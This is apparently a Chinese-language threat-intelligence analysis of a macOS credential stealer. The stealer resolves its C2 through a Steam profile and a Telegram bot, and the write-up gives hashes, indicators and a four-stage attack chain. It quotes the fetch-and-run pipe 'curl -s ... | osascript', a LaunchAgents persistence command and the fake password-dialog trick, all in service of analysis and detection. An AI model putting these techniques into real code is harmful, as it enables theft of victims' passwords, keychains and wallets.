# [sample] MacStealer_SteamTelegramDualDDR_e2b2f428（101 KB Universal Fat 窃密加载器集成 Steam 主页与 Telegram 双死信箱解析 C2）

* **攻击类型**：密码框诱导 · 借助 Steam 个人主页与 Telegram 机器人双死信箱（Dead Drop Resolver）解析 C2 并拉起 `osascript` 假密码框的 macOS 窃密攻击
* **活跃时间与地区**：2025–2026 年 · 跨地区在野分发（MalwareBazaar 收录样本；原档案未披露具体发案数、感染量或涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacStealer-DualDDR`
  * **载荷形态与体积**：`Mach-O Universal Fat` 双架构（`x86_64` + `arm64`，魔数 `cafebabe00000002`，`101,536` 字节），原始记录文件名 `apps.bin`
  * **签名与标识**：Ad-Hoc 临时签名（`adhoc=true`，CodeDirectory 关联标识 `3becfb33490122224b7328caaad4b324UBF-5555494403fb7250d3a63a2ba2e004bb98ebff1d`；无真实开发者证书链，Entitlements 为空）
  * **双死信箱（DDR）解析节点与回连路径**：Steam 社区个人主页 `https://steamcommunity.com/id/phefuckxia`、Telegram 机器人 `https://t.me/phefuckxiabot`；解析出活动域名后拼接 `http://<domain>/api.php?check=1` 与 `get.php?oid=`
  * **持久化路径**：`~/Library/LaunchAgents/com.%s.hprtegdysfovlnga.plist`
  * **核心载荷 SHA-256**：`e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a`
  * **外层归档 SHA-256**：`ad2518573824ca0755bb014df73b68cc4ddfc87c984415741cfa2d02e82e89d1`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-DualDDR_e2b2f42878db_e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a.zip`；解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-DualDDR_e2b2f42878dbbb41.macho`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：轻量双架构载荷投递与启动

* **行为序列与强迫交互**：
  1. 攻击者投递仅 `101,536` 字节的 `Universal Fat` 双架构 Mach-O 独立加载器（原始记录文件名 `apps.bin`，兼容 `x86_64` 与 `arm64`），关联盗版软件、游戏修改器或命令行诱导下载场景。
  2. 载荷不携带任何有效 Apple Developer ID 证书（Entitlements 与证书链均为空），启动后无任何正常应用主界面，直接在后台初始化 `libcurl.4` 网络外联与命令执行能力。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露本阶段具体话术（外层投递载体文案未随单包 Mach-O 留存）。

#### 阶段 2：Steam 主页 + Telegram 机器人双死信箱容灾解析 C2

* **行为序列与强迫交互**：
  1. 为避免硬编码 C2 域名被封禁导致样本失效，加载器内置跨平台双死信箱（DDR）解析机制：通过 AppleScript 请求高信誉合法社区页面 `https://steamcommunity.com/id/phefuckxia` 与 Telegram 机器人 `https://t.me/phefuckxiabot`。
  2. 脚本从 Steam 个人页昵称或 Telegram 页面消息中提取当前活动 C2 域名，并拼接校验与拉取接口 `http://<domain>/api.php?check=1` 与 `get.php?oid=`；任一平台链接被封禁时，仍可通过另一平台完成 C2 寻址恢复。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（死信箱解析与 C2 校验全程在后台静默完成）。

#### 阶段 3：远程拉取执行 AppleScript 假密码框索密（同家族序列参照）

* **行为序列与强迫交互**：
  1. 确认活动 C2 后，加载器通过导入符号 `_system` 执行 `curl -s ... | osascript` 管道命令，从远端动态拉取并运行下一阶段 AppleScript 脚本，同时调用 `/usr/bin/osascript` 作为后续交互与持久化的执行宿主。
  2. 结合 MacStealer 家族标准交互模式，远端下发的 AppleScript 脚本在展示任何实质应用界面前先调用 `display dialog ... with hidden answer`，弹出高仿 `System Preferences` 的模态假密码框索取 macOS 登录密码（注：具体对话框逐字文本由远程脚本动态下发，静态二进制中仅暴露 `osascript` 与管道执行链）。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露远端下发对话框的逐字弹窗文案（相关提示语由 C2 动态下发至 `osascript` 管道执行；同序列前置模态假密码框参照见下方实景图）。

![阶段 3 实景（同家族行为序列参照 · 前置 `System Preferences` 模态密码框）：灰色系统弹窗配有橙色挂锁图标及“System Preferences wants to make changes. Type your password to allow this.”提示，下方仅设密码输入框与 OK 按钮，借前置系统授权名义套取开机密码](../../../../assets/samples/macos/ref_lab_jamf_syspref_single_ok_pwd.png)

#### 阶段 4：LaunchAgents 持久化驻留、窃密外传与退场掩护（同家族序列参照）

* **行为序列与强迫交互**：
  1. 加载器在本地写入持久化配置 `~/Library/LaunchAgents/com.%s.hprtegdysfovlnga.plist`（以 `/usr/bin/osascript` 为执行体），随后执行 `launchctl load` 注册后台自启动驻留。
  2. 取得登录密码后，远端下发的 AppleScript/载荷采集系统钥匙串、浏览器凭据与加密钱包文件经 `libcurl.4` 回传；同家族常在窃密收割后弹出伪造的“应用已损坏、建议推出磁盘映像”系统警告，掩盖后台已完成窃密的事实。
* **真实诱骗原话 / 界面文案**：原文与当前静态样本字节未披露本阶段具体退场提示话术（同序列常见假损坏警告弹窗参照见下方实景图）。

![阶段 4 实景（同家族行为序列参照 · 窃密完成后的假“应用已损坏建议推出映像”退场掩护弹窗）：深色系统警告弹窗带有黄色感叹号三角图标，提示“TinkaOTP”已损坏且无法打开、建议推出磁盘映像（Eject Disk Image / Cancel），消除受害者怀疑](../../../../assets/samples/macos/ref_lab_objsee_fake_damaged_alert.png)

---

### 真实样本静态逆向与代码对抗特征

* **Mach-O 结构与签名属性**：
  * `101,536` 字节 `Universal Fat` Mach-O（`x86_64` + `arm64`，魔数 `cafebabe00000002`），无真实签名证书与 Entitlements（`certs=[]`、`entitlements=[]`），CodeDirectory 关联 Ad-Hoc 标识 `3becfb33490122224b7328caaad4b324UBF-5555494403fb7250d3a63a2ba2e004bb98ebff1d`。
* **双死信箱（DDR）与远程 AppleScript 管道锚点**：
  * 链接动态库 `libcurl.4.dylib`，导入系统命令执行符号 `_system`。
  * 静态明文直接暴露双死信箱解析地址：`https://steamcommunity.com/id/phefuckxia` 与 `https://t.me/phefuckxiabot`。
  * 拼接回连路径：`http://<domain>/api.php?check=1` 与 `get.php?oid=`，并通过 `curl -s ... | osascript` 将远端脚本直接送入 `/usr/bin/osascript` 执行。
* **LaunchAgents 持久化锚点**：
  * 静态明文含路径及加载命令：`~/Library/LaunchAgents/com.%s.hprtegdysfovlnga.plist` 与 `launchctl load ~/Library/LaunchAgents/com.%s.hprtegdysfovlnga.plist`。
* **静态与动态边界说明**：
  * 双死信箱域名解析、`curl -s ... | osascript` 远程脚本执行链以及 `LaunchAgents` 持久化命令均由本地二进制字节直接证实；假密码框具体提示文本与最终窃密采集清单由远端死信箱指向的 C2 动态下发，静态阶段不可见。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于 MalwareBazaar 在野捕获实样及关联情报整理）。
* **真实下载样本**：
  * MalwareBazaar 样本检索：[e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a](https://bazaar.abuse.ch/sample/e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a/)
  * 核心载荷 SHA-256：`e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a`（外层归档 SHA-256：`ad2518573824ca0755bb014df73b68cc4ddfc87c984415741cfa2d02e82e89d1`）
  * 本地样本总库归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-DualDDR_e2b2f42878db_e2b2f42878dbbb41e09cd46f2495d8e645abe352e69f48c122e046d0c5d3b82a.zip`
  * 本地解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-DualDDR_e2b2f42878dbbb41.macho`
